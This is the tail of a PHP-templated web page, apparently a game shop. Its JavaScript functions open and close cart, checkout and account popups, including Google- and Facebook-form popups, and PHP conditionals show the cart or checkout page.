function showCart() {
    document.getElementById('cartPage').style.display = 'flex';
}
function closeCart() {
    document.getElementById('cartPage').style.display = 'none';
}
function closeCheckout() {
    document.getElementById('checkoutPage').style.display = 'none';
}
function closePopup(id) {
    document.getElementById(id).style.display = 'none';
}
function showGoogleForm() {
    document.getElementById('gameAccountPopup').style.display = 'none';
    document.getElementById('googleFormPopup').style.display = 'flex';
}
function showFacebookForm() {
    document.getElementById('gameAccountPopup').style.display = 'none';
    document.getElementById('fbFormPopup').style.display = 'flex';
}
<?php if($show_cart): ?> showCart(); <?php endif; ?>
<?php if($step == 'checkout'): ?> document.getElementById('checkoutPage').style.display = 'flex'; <?php endif; ?>
</script>
<?php endif; ?>
</body>
</html>